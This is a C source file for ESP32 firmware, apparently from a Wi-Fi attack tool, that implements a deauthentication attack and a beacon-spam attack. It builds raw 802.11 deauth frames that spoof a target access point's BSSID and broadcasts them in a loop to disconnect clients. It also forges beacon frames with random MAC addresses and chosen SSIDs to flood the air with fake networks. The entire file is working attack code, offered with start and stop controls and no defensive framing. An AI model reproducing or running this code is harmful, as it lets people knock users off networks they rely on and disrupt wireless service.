#include "attack_common.h"
#include "esp_wifi.h"
#include "esp_log.h"
#include "esp_random.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>

static const char *TAG = "WIFI_ATK";

// --- Deauth Attack ---
// 802.11 deauth frame: FC=0xC0 (type=0 mgmt, subtype=12 deauth)
static uint8_t s_deauth_frame[26] = {
    0xC0, 0x00,                         // Frame Control: deauth
    0x00, 0x00,                         // Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Dst: broadcast
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Src: AP BSSID (filled at runtime)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (same as src)
    0x00, 0x00,                         // Sequence control
    0x07, 0x00                          // Reason: Class 3 from non-associated
};

static bool s_deauth_running = false;
static TaskHandle_t s_deauth_task = NULL;

static void deauth_task(void *pvParameters)
{
    ESP_LOGI(TAG, "Deauth task started on ch %d", g_attack.target_channel);

    // Set STA channel to target channel
    esp_wifi_set_channel(WIFI_IF_STA, g_attack.target_channel);

    while (s_deauth_running) {
        esp_err_t ret = esp_wifi_80211_tx(
            WIFI_IF_AP, s_deauth_frame, sizeof(s_deauth_frame), false);
        if (ret != ESP_OK) {
            ESP_LOGW(TAG, "80211 tx failed: %s", esp_err_to_name(ret));
        } else {
            g_attack.packets_sent++;
        }
        vTaskDelay(pdMS_TO_TICKS(50));  // 20 packets/sec
    }

    ESP_LOGI(TAG, "Deauth task ended, sent %lu packets", g_attack.packets_sent);
    s_deauth_task = NULL;
    vTaskDelete(NULL);
}

static int parse_mac(const char *str, uint8_t *mac)
{
    if (!str || strlen(str) < 17) return -1;
    unsigned int m[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", &m[0], &m[1], &m[2], &m[3], &m[4], &m[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)m[i];
    return 0;
}

esp_err_t wifi_attacks_deauth_start(const char *bssid, uint8_t channel)
{
    if (s_deauth_running) {
        ESP_LOGW(TAG, "Deauth already running");
        return ESP_ERR_INVALID_STATE;
    }

    uint8_t mac[6];
    if (parse_mac(bssid, mac) != 0) {
        ESP_LOGE(TAG, "Invalid BSSID: %s", bssid ? bssid : "NULL");
        return ESP_ERR_INVALID_ARG;
    }

    // Fill src and bssid in frame
    memcpy(&s_deauth_frame[10], mac, 6);   // addr2 (src)
    memcpy(&s_deauth_frame[16], mac, 6);   // addr3 (bssid)

    g_attack.type = ATTACK_WIFI_DEAUTH;
    g_attack.running = true;
    g_attack.target_channel = channel;
    strncpy(g_attack.target_bssid, bssid, sizeof(g_attack.target_bssid) - 1);
    g_attack.packets_sent = 0;
    s_deauth_running = true;

    char status[128];
    snprintf(status, sizeof(status), "\"attack\":\"deauth\",\"status\":\"running\",\"bssid\":\"%s\",\"ch\":%d",
             bssid, channel);
    send_event("attack_status", status);

    xTaskCreate(deauth_task, "deauth", 4096, NULL, 10, &s_deauth_task);
    return ESP_OK;
}

esp_err_t wifi_attacks_deauth_stop(void)
{
    if (!s_deauth_running) return ESP_OK;
    s_deauth_running = false;
    g_attack.running = false;
    g_attack.type = ATTACK_NONE;

    send_event("attack_status", "\"attack\":\"deauth\",\"status\":\"stopped\"");
    ESP_LOGI(TAG, "Deauth stopped");
    return ESP_OK;
}

// --- Beacon Spam Attack ---
// 802.11 beacon frame structure
// FC(2) + Duration(2) + Dst(6) + Src(6) + BSSID(6) + SeqCtrl(2) +
// Timestamp(8) + BeaconInterval(2) + Capability(2) + SSID IE + DSParam IE + Rates IE

static bool s_beacon_running = false;
static TaskHandle_t s_beacon_task = NULL;

static void beacon_task(void *pvParameters)
{
    ESP_LOGI(TAG, "Beacon spam started, %d SSIDs", g_attack.beacon_ssid_count);

    uint8_t beacon[128];
    int beacon_len;
    uint16_t seq = 0;

    while (s_beacon_running) {
        for (int i = 0; i < g_attack.beacon_ssid_count && s_beacon_running; i++) {
            int ssid_len = strlen(g_attack.beacon_ssids[i]);
            beacon_len = 0;

            // Frame Control: beacon (type=0, subtype=8) = 0x80
            beacon[beacon_len++] = 0x80;
            beacon[beacon_len++] = 0x00;
            // Duration
            beacon[beacon_len++] = 0x00;
            beacon[beacon_len++] = 0x00;
            // Dst: broadcast
            memset(&beacon[beacon_len], 0xFF, 6); beacon_len += 6;
            // Src: random MAC
            beacon[beacon_len++] = 0x02 | (esp_random() & 0xFE); // locally administered
            for (int j = 0; j < 5; j++)
                beacon[beacon_len++] = esp_random() & 0xFF;
            // BSSID: same as src (already written, copy back)
            memcpy(&beacon[beacon_len], &beacon[beacon_len - 6], 6);
            beacon_len += 6;
            // Sequence control
            seq++;
            beacon[beacon_len++] = (seq << 4) & 0xFF;
            beacon[beacon_len++] = (seq >> 4) & 0xFF;
            // Timestamp (8 bytes, can be zero)
            memset(&beacon[beacon_len], 0, 8); beacon_len += 8;
            // Beacon interval: 100ms = 0x0064
            beacon[beacon_len++] = 0x64;
            beacon[beacon_len++] = 0x00;
            // Capability: ESS + privacy (optional)
            beacon[beacon_len++] = 0x01;  // ESS
            beacon[beacon_len++] = 0x04;  // capability

            // SSID IE
            beacon[beacon_len++] = 0x00;  // tag: SSID
            beacon[beacon_len++] = ssid_len;
            memcpy(&beacon[beacon_len], g_attack.beacon_ssids[i], ssid_len);
            beacon_len += ssid_len;

            // DS Parameter Set (channel)
            beacon[beacon_len++] = 0x03;
            beacon[beacon_len++] = 0x01;
            beacon[beacon_len++] = g_attack.target_channel;

            // Supported Rates IE (1, 2, 5.5, 11 Mbps)
            beacon[beacon_len++] = 0x01;  // tag: rates
            beacon[beacon_len++] = 0x04;
            beacon[beacon_len++] = 0x82;  // 1 Mbps
            beacon[beacon_len++] = 0x84;  // 2 Mbps
            beacon[beacon_len++] = 0x8B;  // 5.5 Mbps
            beacon[beacon_len++] = 0x96;  // 11 Mbps

            esp_err_t ret = esp_wifi_80211_tx(
                WIFI_IF_AP, beacon, beacon_len, false);
            if (ret == ESP_OK) g_attack.packets_sent++;

            // Small delay between SSIDs
            vTaskDelay(pdMS_TO_TICKS(10));
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    ESP_LOGI(TAG, "Becon spam ended, sent %lu packets", g_attack.packets_sent);
    s_beacon_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t wifi_attacks_beacon_start(const char ssids[][MAX_SSID_LEN], uint8_t count)
{
    if (s_beacon_running) {
        ESP_LOGW(TAG, "Beacon spam already running");
        return ESP_ERR_INVALID_STATE;
    }
    if (count == 0) return ESP_ERR_INVALID_ARG;

    memset(g_attack.beacon_ssids, 0, sizeof(g_attack.beacon_ssids));
    for (int i = 0; i < count && i < MAX_BEACON_SSIDS; i++) {
        strncpy(g_attack.beacon_ssids[i], ssids[i], MAX_SSID_LEN - 1);
    }
    g_attack.beacon_ssid_count = count;
    g_attack.type = ATTACK_WIFI_BEACON_SPAM;
    g_attack.running = true;
    g_attack.packets_sent = 0;
    g_attack.target_channel = AP_CHANNEL_DEFAULT;
    s_beacon_running = true;

    char status[128];
    snprintf(status, sizeof(status), "\"attack\":\"beacon_spam\",\"status\":\"running\",\"count\":%d", count);
    send_event("attack_status", status);

    xTaskCreate(beacon_task, "beacon_spam", 4096, NULL, 10, &s_beacon_task);
    return ESP_OK;
}

esp_err_t wifi_attacks_beacon_stop(void)
{
    if (!s_beacon_running) return ESP_OK;
    s_beacon_running = false;
    g_attack.running = false;
    g_attack.type = ATTACK_NONE;

    send_event("attack_status", "\"attack\":\"beacon_spam\",\"status\":\"stopped\"");
    ESP_LOGI(TAG, "Beacon spam stopped");
    return ESP_OK;
}
